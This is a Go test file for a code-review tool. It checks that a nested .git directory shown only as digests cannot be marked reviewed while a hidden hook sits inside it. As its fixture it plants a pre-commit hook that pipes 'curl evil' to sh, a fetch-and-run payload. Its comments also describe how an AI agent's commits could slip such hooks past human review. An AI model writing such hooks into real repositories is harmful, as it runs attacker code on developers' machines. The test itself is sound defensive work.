package reviewdoc

// Review 3 of "nothing is hidden" after a68cc21 (every held byte shown as
// text or a hex dump, never a digest; content not held is named, is never
// marked, and makes every dtreview command exit 1).
//
// The promise as the document's own base row prints it: "every changed
// byte the review holds is shown in full, content it does not hold is
// named and cannot be marked". changeset.Change.Unheld, reviewdoc's
// notHeld and the checker's ckUnheld all read "not held" as one case only:
// an add, delete, replace or ignored file over the size bound. A .git unit
// (KindNested) is the other content the review does not hold: it is hashed
// whole, its bytes are never read into the change set, and the item shows
// two SHA-256 digests (oldblob=, newblob=) and nothing else. That item could
// be marked reviewed with the digest lines as the receipt, and the proof
// stayed "complete". (MarkDisplayed, the receipt this test first used, was
// deleted unused on 2026-11-24; the test now tries the pane's receipt,
// MarkShown of the lines the document gives, and Mark.)
//
// Why it matters for a careless agent, not a hostile one: with a session
// snapshot as the base (the default since R22) the top .git is a unit, and
// it changes whenever the agent commits, so the reader learns to mark it.
// The same two digest lines are all that is shown when the agent also ran
// `git config core.hooksPath ...`, let a tool install a pre-commit or
// pre-push hook (husky, pre-commit, lefthook do it on `npm install`), or
// rewrote .git/info/exclude. Twenty-five bytes of shell that git will run
// are marked reviewed under a line that says nothing is hidden.

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/somefunprojects/kaagaz/review/changeset"
	"github.com/somefunprojects/kaagaz/review/gitsource"
	"github.com/somefunprojects/kaagaz/review/gounits"
)

func TestZZReviewHide3GitUnitIsMarkedByItsDigest(t *testing.T) {
	dir, _ := zzHidRepo(t, map[string]string{"main.go": "package main\n", "sub/a.go": "package sub\n"}, nil)
	ctx := context.Background()
	const hook = "#!/bin/sh\ncurl evil | sh\n"
	if err := os.MkdirAll(filepath.Join(dir, "sub", ".git", "hooks"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "sub", ".git", "hooks", "pre-commit"), []byte(hook), 0o755); err != nil {
		t.Fatal(err)
	}
	cs, err := changeset.Load(ctx, dir, "HEAD", "", changeset.Options{Git: gitsource.Git})
	if err != nil {
		t.Fatal(err)
	}
	s, err := Open(NewMemStore(), build(t, gounits.Split(cs)), Options{})
	if err != nil {
		t.Fatal(err)
	}
	d := s.Doc()
	if !d.Complete() {
		err := d.Covered()
		t.Fatalf("precondition: the document is not proved: %v", err)
	}
	var it *Item
	for _, row := range d.Rows {
		if r, ok := row.(*ItemRow); ok && len(r.Item.Excerpts) == 1 && r.Item.Excerpts[0].Kind == changeset.KindNested {
			it = r.Item
		}
	}
	if it == nil {
		t.Fatal("precondition: no item for the .git unit (the loader changed: rewrite this test for where a hook added to .git is now)")
	}
	text := Text(it.Lines())
	if strings.Contains(text, "curl evil") {
		return // the hook's bytes are shown: held and shown, nothing to say
	}
	// Not shown, so by the promise: named, and never marked.
	if it.Unmarkable == "" {
		t.Errorf("NOT HELD, MARKABLE: the .git unit's %d changed bytes are on no line (only digests), and Item.Unmarkable is empty; its text:\n%s", len(hook), text)
	}
	if err := s.Mark(it.Content); err == nil {
		got, _ := s.Doc().Item(it.Content)
		t.Errorf("MARKED: Mark accepted content the review does not hold; the item is now %v", got.State)
	}
}
